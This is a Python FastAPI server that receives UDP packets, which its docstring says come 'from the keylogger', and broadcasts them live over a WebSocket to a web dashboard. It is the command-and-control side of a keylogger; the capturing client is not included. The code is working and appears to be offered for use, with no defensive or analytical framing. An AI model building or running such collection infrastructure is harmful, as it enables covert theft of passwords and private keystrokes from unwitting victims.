import asyncio
import uvicorn
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from typing import Set

# --- Server Configuration ---
UDP_HOST = "0.0.0.0"
UDP_PORT = 9999
# --------------------------

# Initialize the FastAPI application
app = FastAPI()

@app.get("/")
def read_root():
    return {"status": "ok"}

class ConnectionManager:
    """Manages active WebSocket connections for the UI."""
    def __init__(self):
        self.active_connections: Set[WebSocket] = set()

    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.active_connections.add(websocket)
        print(f"UI client connected: {websocket.client.host}:{websocket.client.port}")

    def disconnect(self, websocket: WebSocket):
        self.active_connections.discard(websocket)
        print(f"UI client disconnected: {websocket.client.host}:{websocket.client.port}")

    async def broadcast(self, message: str):
        """Broadcasts a message to all connected UI clients."""
        if self.active_connections:
            await asyncio.gather(*[conn.send_text(message) for conn in self.active_connections])

# Create a single instance of the manager
manager = ConnectionManager()

class UDPServerProtocol(asyncio.DatagramProtocol):
    """Handles incoming UDP packets from the keylogger."""
    def __init__(self, manager: ConnectionManager):
        self.manager = manager

    def connection_made(self, transport):
        print(f"UDP server listening on port {UDP_PORT}...")
        self.transport = transport

    def datagram_received(self, data, addr):
        message = data.decode()
        asyncio.create_task(self.manager.broadcast(message))

# This is the new, important part!
# We register an event that runs once when the FastAPI application starts.
@app.on_event("startup")
async def startup_event():
    """
    This function will be called when the Uvicorn server starts.
    It creates the UDP server in the background.
    """
    loop = asyncio.get_running_loop()
    await loop.create_datagram_endpoint(
        lambda: UDPServerProtocol(manager),
        local_addr=(UDP_HOST, UDP_PORT)
    )

@app.websocket("/ws/ui")
async def websocket_endpoint(websocket: WebSocket):
    """WebSocket endpoint for the web UI to connect to."""
    await manager.connect(websocket)
    try:
        while True:
            await websocket.receive_text()
    except WebSocketDisconnect:

        manager.disconnect(websocket)
